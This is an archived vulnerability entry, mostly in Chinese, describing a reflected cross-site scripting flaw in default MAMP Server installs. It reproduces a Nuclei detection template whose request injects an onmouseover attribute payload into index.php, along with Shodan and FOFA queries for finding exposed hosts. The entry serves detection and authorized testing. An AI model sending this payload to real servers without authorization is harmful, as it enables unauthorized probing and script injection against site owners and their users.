---
title: 'mamp-server-xss: MAMP Server - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: ''
product: MAMP Server
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/mamp/mamp-server-xss.yaml
biupoc_url: https://poc.biu.life/ti/XVeVlALNrKLAxJiThCLQKz9Sgl24O_GvxX12INvZ4qK-kSUPJZvkTpQ3nXk1jJoJtuQSN7dplm0j8V3bCYp6cXWrK4DsM5f6
references:
- https://pentest-tools.com/vulnerabilities-exploits/mamp-server-cross-site-scripting_26073
- https://s4e.io/tools/mamp-server-cross-site-scripting-xss
- https://octagon.net/blog/2022/01/26/mamp-server-preauth-xss-leading-to-host-compromise-0day/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.2
- https://mampsupportforum.com/viewtopic.php?t=165
- https://www.sjoerdlangkemper.nl/2017/07/19/drive-by-remote-code-execution-in-mamp/
---

# mamp-server-xss: MAMP Server - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XVeVlALNrKLAxJiThCLQKz9Sgl24O_GvxX12INvZ4qK-kSUPJZvkTpQ3nXk1jJoJtuQSN7dplm0j8V3bCYp6cXWrK4DsM5f6) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：MAMP Server
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A Cross-Site Scripting (XSS) vulnerability exists in the default installation of MAMP server. The file `/Applications/MAMP/htdocs/index.php` is susceptible to malicious input, allowing attackers to inject JavaScript code that executes in the context of the victim's browser. This vulnerability can be exploited without prior authentication.

## PoC

```yaml
id: mamp-server-xss

info:
  name: MAMP Server - Cross-Site Scripting
  author: ritikchaddha
  severity: medium
  description: |
    A Cross-Site Scripting (XSS) vulnerability exists in the default installation of MAMP server. The file `/Applications/MAMP/htdocs/index.php` is susceptible to malicious input, allowing attackers to inject JavaScript code that executes in the context of the victim's browser. This vulnerability can be exploited without prior authentication.
  impact: |
    Exploiting this vulnerability can allow attackers to execute arbitrary JavaScript in the victim's browser.
  remediation: |
    Implement input validation and output encoding to sanitize user inputs. Apply the vendor-supplied patch or upgrade MAMP to a version where the vulnerability is resolved.
  reference:
    - https://octagon.net/blog/2022/01/26/mamp-server-preauth-xss-leading-to-host-compromise-0day/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N
    cvss-score: 5.3
    cwe-id: CWE-79,CWE-83
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"MAMP"
    fofa-query: title="MAMP"
  tags: mamp,server,xss,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/index.php/test"%20onmouseover="alert(document.domain);"%20style="font-size:100000px;background-color:white";'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'MAMP'
          - 'test" onmouseover="alert(document.domain);" style'
        condition: and

      - type: word
        part: content_type
        words:
          - 'text/html'

      - type: status
        status:
          - 200
# digest: 490a00463044022067550c7126c3c1f6d813245df9fc2b7b2ee6fdf434cd00feb34088af3437ec73022041bce7c6bd0a7f661ea1fdfa1c1935eeaf595b4f1861e03a8f71ee02cc52ab85:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_mamp-server-xss-mamp-server-cross-site-scripting.yaml`](../../pocs/2025/2025_mamp-server-xss-mamp-server-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/mamp/mamp-server-xss.yaml
- https://pentest-tools.com/vulnerabilities-exploits/mamp-server-cross-site-scripting_26073
- https://s4e.io/tools/mamp-server-cross-site-scripting-xss
- https://octagon.net/blog/2022/01/26/mamp-server-preauth-xss-leading-to-host-compromise-0day/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.2
- https://mampsupportforum.com/viewtopic.php?t=165
- https://www.sjoerdlangkemper.nl/2017/07/19/drive-by-remote-code-execution-in-mamp/
